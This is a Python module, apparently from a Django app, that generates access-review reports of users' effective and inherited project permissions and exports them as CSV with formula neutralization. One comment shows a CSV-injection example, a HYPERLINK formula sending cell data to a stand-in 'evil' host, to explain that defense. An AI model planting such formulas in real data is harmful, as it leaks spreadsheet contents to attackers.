"""Who has what, and why — the two reports an access review actually needs.

`access_review_rows` answers "show me everything", one row per
(user, target, module, verbs, source). It is the artefact handed to an auditor,
and the reason §D-9 refuses per-user exception rows: a review has to stay a
page, not a per-person investigation.

`inherited_access` answers the narrower and more urgent question this chantier
opened: *who reads a project only because their organization role still carries
the original role-based inherited read* (C-2). Those are the people an administrator
has to look at one by one before tightening, and the list is what makes that
possible instead of theoretical.
"""

import csv
import io

from apps.organizations.models import OrganizationMembership
from apps.projects.models import Project, UserProjectRole

from .enums import ProjectAccess, Scope
from .models import RoleProfile
from .resolver import effective_organization_grid, effective_project_grid


def _resolved_profile(assignment, scope, builtins):
    if assignment.role_profile_id:
        return assignment.role_profile
    return builtins.get((scope, assignment.role))


def _builtin_index():
    return {
        (profile.scope, profile.code): profile
        for profile in RoleProfile.objects.filter(is_builtin=True)
    }


def access_review_rows(organization):
    """One row per (user, target, module). Sorted so two exports of an
    unchanged organization are byte-identical — a diffable artefact is worth
    more to an auditor than an arbitrary ordering."""
    builtins = _builtin_index()
    memberships = list(
        OrganizationMembership.objects.filter(organization=organization)
        .select_related("user", "role_profile")
        .order_by("user__username")
    )
    projects = list(
        Project.objects.filter(organization=organization).order_by("name")
    )
    project_roles = list(
        UserProjectRole.objects.filter(project__organization=organization).select_related(
            "user", "project", "role_profile"
        )
    )
    roles_by_user_project = {}
    for role in project_roles:
        roles_by_user_project.setdefault((role.user_id, role.project_id), []).append(role)

    # The resolver is called once per (user, project) rather than batched: a
    # review is run by hand, a handful of times a year, and reusing the single
    # authoritative resolution path matters far more here than the query count.
    rows = []
    for membership in memberships:
        user = membership.user
        org_profile = _resolved_profile(membership, Scope.ORGANIZATION, builtins)
        org_role_label = org_profile.name if org_profile else membership.role

        org_grid = effective_organization_grid(user, organization) or {}
        for module in sorted(org_grid):
            rows.append(
                {
                    "user": user.username,
                    "email": user.email,
                    "scope": "organization",
                    "target": organization.slug,
                    "roles": org_role_label,
                    "module": module,
                    "actions": " ".join(sorted(org_grid[module])),
                    "source": "organization",
                }
            )

        inherits = org_profile is not None and org_profile.project_access != ProjectAccess.NONE
        for project in projects:
            held = roles_by_user_project.get((user.id, project.id), [])
            grid = effective_project_grid(user, project) or {}
            if not grid:
                continue
            labels = []
            for role in held:
                profile = _resolved_profile(role, Scope.PROJECT, builtins)
                labels.append(profile.name if profile else role.role)
            for module in sorted(grid):
                rows.append(
                    {
                        "user": user.username,
                        "email": user.email,
                        "scope": "project",
                        "target": project.name,
                        "roles": " + ".join(sorted(labels)) if labels else "",
                        "module": module,
                        "actions": " ".join(sorted(grid[module])),
                        # The column that makes the report actionable: an
                        # `inherited` row is access nobody ever granted on
                        # purpose.
                        "source": "role" if held else ("inherited" if inherits else "unknown"),
                    }
                )
    return rows


REVIEW_COLUMNS = ("user", "email", "scope", "target", "roles", "module", "actions", "source")


# A cell starting with one of these is a formula to Excel and LibreOffice.
# Usernames, emails and project names are user-chosen, so a member named
# `=HYPERLINK("https://evil/?"&A2)` would run in the administrator's
# spreadsheet. Prefixing a quote makes it text (OWASP "CSV injection").
_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _neutralize_formula(value):
    if isinstance(value, str) and value.startswith(_FORMULA_PREFIXES):
        return "'" + value
    return value


def rows_to_csv(rows):
    buffer = io.StringIO()
    writer = csv.DictWriter(buffer, fieldnames=REVIEW_COLUMNS, extrasaction="ignore")
    writer.writeheader()
    writer.writerows({key: _neutralize_formula(value) for key, value in row.items()} for row in rows)
    return buffer.getvalue()


def inherited_access(organization):
    """People whose read on a project comes only from their organization role.

    Reported per user with the list of projects concerned, because the decision
    an administrator makes is per person ("does Camille still need to see
    everything?"), not per project.
    """
    builtins = _builtin_index()
    projects = list(Project.objects.filter(organization=organization).order_by("name"))
    if not projects:
        return []

    roles_by_user = {}
    for role in UserProjectRole.objects.filter(project__organization=organization):
        roles_by_user.setdefault(role.user_id, set()).add(role.project_id)

    entries = []
    for membership in (
        OrganizationMembership.objects.filter(organization=organization)
        .select_related("user", "role_profile")
        .order_by("user__username")
    ):
        profile = _resolved_profile(membership, Scope.ORGANIZATION, builtins)
        if profile is None or profile.project_access == ProjectAccess.NONE:
            continue
        held = roles_by_user.get(membership.user_id, set())
        reached = [project for project in projects if project.id not in held]
        if not reached:
            continue
        entries.append(
            {
                "membership_id": membership.id,
                "user_id": membership.user_id,
                "username": membership.user.username,
                "email": membership.user.email,
                "role": membership.role,
                "role_label": profile.name,
                "project_access": str(profile.project_access),
                "projects": [{"id": project.id, "name": project.name} for project in reached],
            }
        )
    return entries
